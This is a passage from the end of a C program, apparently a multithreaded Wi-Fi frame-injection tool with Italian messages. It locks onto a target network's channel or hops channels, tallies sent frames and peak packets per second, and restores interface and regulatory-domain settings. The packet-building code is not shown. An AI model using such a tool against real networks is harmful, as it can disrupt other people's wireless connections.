            printf("\x1b[35m[!] CHANNEL LOCK: canale %d (no hopping)\x1b[0m\n", lock_chan);
            logline("info", "event=channel_lock chan=%d", lock_chan);
        } else {
            // Do NOT fall back to g_channels[0]: that would lock a likely-wrong
            // channel. Keep hopping so the target is at least covered.
            locked = 0;
            fprintf(stderr,
                "\x1b[31m[!] --lock-channel: canale del target non risolto "
                "(nessun beacon, scansione mancata o SSID nascosto). "
                "Mantengo il channel hopping.\x1b[0m\n");
            logline("warn", "event=channel_lock_unresolved fallback=hopping");
        }
    }

    int c_idx = 0;
    g_current_chan = locked ? lock_chan : g_channels[0];
    set_channel(g_ifname, g_current_chan);
    usleep(150000);
    long long start = now_ms();

    while (running) {
        long long now = now_ms();
        if (!locked && (now - start) >= g_hold_ms) {
            g_hopping = 1;
            usleep(10000);
            c_idx++;
            g_current_chan = g_channels[c_idx % g_num_channels];
            set_channel(g_ifname, g_current_chan);
            usleep(50000);
            start = now_ms();
            g_hopping = 0;
        }

        unsigned long long tot_a = 0, tot_s = 0, tot_e = 0;
        for (int t = 0; t < n; t++) {
            tot_a += ctxs[t].local_attempted;
            tot_s += ctxs[t].local_sent;
            tot_e += ctxs[t].local_errors;
        }
        static unsigned long long last_a = 0, last_s = 0, last_e = 0;
        if (tot_a > last_a) g_total_attempted += (tot_a - last_a);
        if (tot_s > last_s) g_total_sent += (tot_s - last_s);
        if (tot_e > last_e) g_total_errors += (tot_e - last_e);
        last_a = tot_a;
        last_s = tot_s;
        last_e = tot_e;

        usleep(50000);
    }

    printf("\n\x1b[33m[*] Cleanup...\x1b[0m\n");
    running = 0;
    usleep(500000);
    for (int t = 0; t < n; t++) pthread_join(threads[t], NULL);
    if (g_verify) pthread_join(vthread, NULL);
    pthread_join(dthread, NULL);

    printf("\x1b[36m══════════════════ STATS FINALI ══════════════\x1b[0m\n");
    printf("  Tentati:      \x1b[37m%llu\x1b[0m\n", g_total_attempted);
    printf("  Inviati (OK): \x1b[32m%llu\x1b[0m\n", g_total_sent);
    printf("  Falliti:      \x1b[31m%llu\x1b[0m\n", g_total_errors);
    if (g_verify) printf("  Verificati aria: \x1b[34m%llu\x1b[0m\n", g_verified_on_air);
    printf("  Peak PPS:     \x1b[35m%llu\x1b[0m\n", g_peak_pps);
    printf("\x1b[36m═══════════════════════════════════════════════\x1b[0m\n");

    if (g_log) {
        logline("info", "event=summary attempted=%llu sent=%llu errors=%llu air=%llu peak_pps=%llu",
                g_total_attempted, g_total_sent, g_total_errors, g_verified_on_air, g_peak_pps);
        fclose(g_log);
        g_log = NULL;
    }

    cleanup_atexit();  // restore managed mode / NM / reg-domain
    printf("\x1b[32m[✓] Fatto.\x1b[0m\n");
    return 0;
}
#endif /* OMEGA_TEST_BUILD */
